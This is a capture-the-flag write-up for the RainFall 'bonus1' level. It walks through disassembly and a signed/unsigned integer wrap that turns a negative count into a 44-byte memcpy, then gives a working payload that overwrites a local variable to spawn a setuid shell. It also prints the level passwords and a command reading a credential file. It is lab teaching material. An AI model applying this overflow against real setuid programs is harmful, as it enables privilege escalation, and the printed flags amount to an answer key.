# bonus1

| | |
| --- | --- |
| login | `bonus1` / `cd1f77a585965341c37a1774a1d1686326e1fc53aaa5459c840409d4d06523c9` (bonus0's flag) |
| next pass (bonus2) | `579bd19263eb8655e4cf7b742d75edf8c38226925d78db8163506f5191825245` |

setuid bonus2. Two arguments: a count and a payload (see `source.c`).

```
 8048438:  call atoi            ; n = atoi(argv[1])         n at esp+0x3c
 8048441:  cmp DWORD [esp+0x3c],0x9
 8048446:  jle  804844f         ; n <= 9 ? continue : return 1
 8048453:  lea ecx,[eax*4]      ; size = n * 4
 8048473:  call memcpy          ; memcpy(buf, argv[2], n*4) buf at esp+0x14
 8048478:  cmp DWORD [esp+0x3c],0x574f4c46   ; n == "FLOW" ?
 8048499:  call execl           ; execl("/bin/sh", "sh", 0)
```

Two things don't line up. The guard `jle` is a *signed* compare, so any negative `n`
passes `n <= 9`. But the size handed to `memcpy` is `n * 4`, and `memcpy` takes a `size_t`,
an *unsigned* value. So a negative `n` sails through the check and then gets reinterpreted
as a huge (or, after the `*4` wraps, a small) copy length.

And the only thing that spawns a shell is `n == 0x574f4c46`. That's `1464814662`, which is
way more than `9`, so you can never set `n` to it through `atoi` and still pass the guard.
`n` has to be rewritten *after* the check. `memcpy` is what rewrites it.

## the wrap

`buf` is at `esp+0x14`, `n` at `esp+0x3c`: `n` sits `0x28` = 40 bytes above `buf`. To land
on `n`, `memcpy` has to write 44 bytes (40 to fill `buf`, 4 more into `n`). So I want
`n * 4 == 44` as an unsigned 32-bit value, while `n` itself stays `<= 9` signed (i.e.
negative).

```
n * 4 ≡ 44 (mod 2^32),  n < 0
n = -1073741813   ->   n = 0xC000000B
0xC000000B * 4 = 0x30000002C  ->  truncated to 32 bits = 0x2C = 44
```

`atoi("-1073741813")` gives exactly that. Signed it's negative, so `<= 9` holds; as the
`memcpy` size it wraps to 44.

`-1073741813` is not a number I reached through wisdom. I wanted `n*4` to land on 44, asked a
calculator, and that is what fell out. If it looks cursed, that is because it is, and it works.

## the payload

44 bytes: 40 of filler, then the 4 bytes that overwrite `n`. Set those to `0x574f4c46`
little-endian = `\x46\x4c\x4f\x57` (the ASCII "FLOW"). After the copy, `n == 0x574f4c46`,
the second `if` fires, and `execl("/bin/sh", "sh", 0)` runs as bonus2.

```bash
bonus1@RainFall:~$ ./bonus1 -1073741813 "$(python -c 'print "A"*40 + "\x46\x4c\x4f\x57"')"
id
uid=2011(bonus1) gid=2011(bonus1) euid=2012(bonus2) ...
cat /home/user/bonus2/.pass
579bd19263eb8655e4cf7b742d75edf8c38226925d78db8163506f5191825245
```

`Ressources/exploit.sh` is the one-liner.
